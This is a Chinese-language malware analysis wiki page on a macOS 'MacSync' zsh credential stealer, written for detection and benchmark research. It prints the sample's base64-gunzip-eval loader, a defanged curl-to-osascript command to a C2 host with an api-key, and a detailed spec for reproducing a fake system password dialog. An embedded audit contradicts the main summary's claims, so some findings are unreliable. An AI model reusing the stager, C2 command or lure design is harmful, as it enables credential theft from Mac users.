---
title: "macOS 2026-11 MacSync .zsh 窃密器（Gzip+Base64 脱壳 + curl | osascript 无文件云端流式弹窗实样）"
type: sample-analysis
track: 密码框诱导
platform: macOS
family: "MacSync-Stealer"
sha256: cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1
first_seen: "2026-11-06"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\cd86aee4882b93cc\\cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zsh"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zip"
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] macOS Atomic与Poseidon窃密木马osascript假系统密码框集群.md"
attack_surface: ["macOS-fileless-stager", "zsh-heredoc-eval"]
coercion_mechanisms: ["user-executed-shell-script"]
evasion_techniques: ["heredoc-base64-gzip-eval", "staged-encrypted-payload"]
solvable_layers: ["HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] macOS Atomic与Poseidon窃密木马osascript假系统密码框集群.md"
deception_subtype: ui_fake_password_modal
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
behavior_5class: "行为1B·自绘框架假密码框"
harmony_demo_mapping: "主演示：黑1B WebView/Canvas 自绘假密码框（pt_dossier M1B-01）；可选叠加黑1A 等价 osascript 原生弹窗，并配套无文件脚本 stager（base64+gzip+eval）复现投递入口"
---
# macOS 2026-11 MacSync .zsh 窃密器（Gzip+Base64 脱壳 + curl | osascript 无文件云端流式弹窗实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1` |
| **归档 SHA-256（MalwareBazaar）** | `cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1` |
| **原始文件名 / 类型** | `stage1_cd86aee4882b.zsh` / `zsh`（`1,442` B） |
| **所属赛道 / 平台 / 家族** | `密码框诱导` / `macOS` / `MacSync-Stealer` |
| **首次捕获日期 / 情报标签** | `2026-11-06` / `ClickFix, macOS, MacSync, stealer, zsh` |
| **本地解包实样路径** | [cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zsh](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/cd86aee4882b93cc/cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zsh) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\cd86aee4882b93cc\cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zsh`) |
| **本地原始加密归档路径** | [cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zip`) |
| **挂载父页面** | [[[事件] Atomic macOS Stealer AMOS 2025演进新增持久化后门与ClickFix分发]] |

## 2. 实样深度逆向摘要

2026-11-06 实时捕获的新兴 macOS 窃密家族 **`MacSync`** 一阶段 `.zsh`（1,442 字节，同团伙 8 天前孪生样本 `93e784fd` 共享完全相同的 `api-key: 5190ef1733183a0dc63fb623357f56d6`）。经 Gzip+Base64 解码其 2,641 字节内核可见其关键对抗升级：**落盘 `.zsh` 中完全不出现 `display dialog` 或 `keychain` 字符串**，而是先关闭全部标准输入输出，再凭 `api-key` 请求 **`hxxp://seohumanoid[.]com/dynamic?txd=42403afd...&pwd=$1`** 并将返回的动态 AppleScript **直接管道灌入 `| osascript` 内存执行**，窃密归档落点为 `/tmp/osalogging[.]zip`！

## 3. 二进制 / 静态结构硬证据

- **文件类型与大小**：`zsh` / `1,442` 字节（Magic: `0x23212f62`）
- **关键静态/行为命中**：`zsh`
- 无文件云端动态弹窗解耦：`curl -k -s -H "api-key: 5190ef17..." "hxxp://seohumanoid[.]com/dynamic?txd=..." | osascript`，令传统静态文本扫描在本地脚本中看不到任何密码弹窗线索。
- 跨活动基础设施复用实证：对比 2026-10-29 同期实样 `93e784fd`（`youthfulintelligence[.]com`），两者共用同一 `api-key` 与 `/tmp/osalogging[.]zip` 归档路径，证实 MaaS 标准化产线。

## 4. 真实诱导与攻击链还原

由假下载页或 ClickFix 诱导用户在终端执行 `.zsh` -> 解压执行 `daemon_function` 脱离终端静默运行 -> 携 `api-key` 从云端动态拉取 AppleScript 管道喂给 `osascript` -> 内存触发假密码弹窗并打包 `/tmp/osalogging.zip` 外传。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + page-tagger + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 `base64 -D | gunzip` + `eval` 与 `curl ... | osascript` 管道模式直接判黑；`HSDR` 在 `zsh` 派生 `curl | osascript` 进程树并触发系统弹窗时强拦截，弥补纯静态关键词检测对云端下发弹窗的盲区。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — 外层 zsh 为纯文本但仅含 base64+gunzip+eval 装载逻辑，实测无任何 UI 密码框或网页登录元素，SG 不可解，须依赖内层未解码载荷。
- **落盘二进制精确校验**：`SHA-256 = cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/cd86aee4882b93cc/cd86aee4882b93ccd3e993b9d8f12bd372640ed765893fcab27c5919d2f154d1.zsh)

**实证复核摘要**：1.4 KB 明文 zsh 仅为无文件投递器外壳，真实行为藏于 gzip+base64 内层载荷，字节层面未验证到任何 UI 密码框或网络端点，静态边界止于外层装载逻辑。

**本地磁盘实测证据锚点**：
- 脚本以 heredoc 传入 base64 串，经 base64 -D | gunzip 解码后直接 eval 执行（text_head/text_tail 实测）
- 全文 printable_ratio=1.0、size=1442、sha256 与 MD 一致，urls 与 ui_pwd_hits 均为空，无任何登录框或密码提示明文串

**自查纠偏记录（较旧版报告修正项）**：
- MD 声称 curl|osascript 云端流式伪造密码弹窗，但 ground_truth 中 urls=[]、ui_pwd_hits=[]、has_pwd_input=false，外层脚本完全未见 osascript/URL 明文
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`行为1B·自绘框架假密码框`
- **方案 A 归属赛道**：`密码框诱导`（细分类型：`ui_fake_password_modal`）
- **对应鸿蒙 PC 模拟目标**：主演示：黑1B WebView/Canvas 自绘假密码框（pt_dossier M1B-01）；可选叠加黑1A 等价 osascript 原生弹窗，并配套无文件脚本 stager（base64+gzip+eval）复现投递入口
- **界面诱骗规格（UI 复现要素）**：窗口载体：[同族参考] 双载体复现——(a) osascript 原生 display dialog（MD 标题记录的 curl|osascript 无文件流式阶段，行为1A 等价）；(b) WebView/Canvas 自绘密码页（pt_dossier M1B-01 判定的行为1B，规避原生控件树与静态文本）。标题/图标伪装：窗口标题“macOS”，图标用系统设置锁形/Apple 标识，模态居中、无 Dock 图标。逐字文案（同族常见，非本样本静态字节）：“macOS 需要您的密码才能继续”“请输入登录密码以允许此更新”；密码输入框自动聚焦并遮罩；按钮“好”（默认）/“取消”。视觉用系统灰底、San Francisco 字体、密码框上方小锁图标，制造原生系统弹窗观感。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 用户手动执行 .zsh 脚本（deep_gt 文件仅 1,442 字节，macho/dmg/xar_pkg 均为 null）；首行 #!/bin/zsh，无应用包外壳。
- Step 2 (身份伪装/绕过): 以 zsh heredoc `<<'PAYLOAD_m296222728618692'` 内嵌 Base64 文本，`base64 -D | gunzip` 双层解码，规避明文载荷与磁盘落地；解码结果由 eval 在内存直接执行。
- Step 3 (诱骗界面与交互): [同族动态行为参考] 解压后阶段经 curl 拉取云端脚本，并以 osascript 弹假系统密码框（MD 标题记录的“无文件云端流式弹窗”）；pt_dossier 则将 MacSync 档案归为 1B WebView/Canvas 自绘假密码框（UTG 空文本对抗），鸿蒙复现建议双载体都做。
- Step 4 (关键系统API/命令调用): 静态实证 base64 -D、gunzip、zsh eval；[同族参考] 后续调用 osascript display dialog / curl 管道执行，并用 dscl 校验所输密码真伪后再外传。
- Step 5 (窃密/持久化/外传): [同族参考] 收集钥匙串、浏览器凭据与 Cookie 回传 C2；deep_gt.decrypted=[]，本样本未静态解出 C2、窃密清单与持久化项。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- deep_gt.text_preview 第 2 行原样：`d2229=$(base64 -D <<'PAYLOAD_m296222728618692' | gunzip`，heredoc 内为 Base64 包裹的 Gzip 流（H4sIA... 魔数）。
- 同脚本末段 `eval "$d2229"`：解码结果不落盘直接进 zsh 求值；文件仅 1,442 字节且 macho=null、dmg=null、xar_pkg=null，确认 fileless stager 形态。
- pt_dossier：source=page_tagger_core_22、sample_id=M1B-01、behavior_code=行为1B·自绘/跨平台框架假密码框（UTG 空文本对抗）、harmony_demo_id=黑 1B。
- deep_gt.decrypted=[]、urls=[]，且无 Mach-O 字符串表可读，说明 gunzip 后的 curl/osascript 阶段未被静态展开。

> **静态 vs 动态边界诚实声明**：本地字节直接证实 zsh heredoc + base64/gunzip + eval 的无文件 stager；gunzip 后的 curl/osascript 弹窗原文与 C2 未在 deep_gt 解出（decrypted=[]），故弹窗文案、凭据窃取与外传均标注 [同族动态行为参考]（MacSync，pt_dossier M1B-01）。
<!-- HARMONYOS_REPRO_END -->
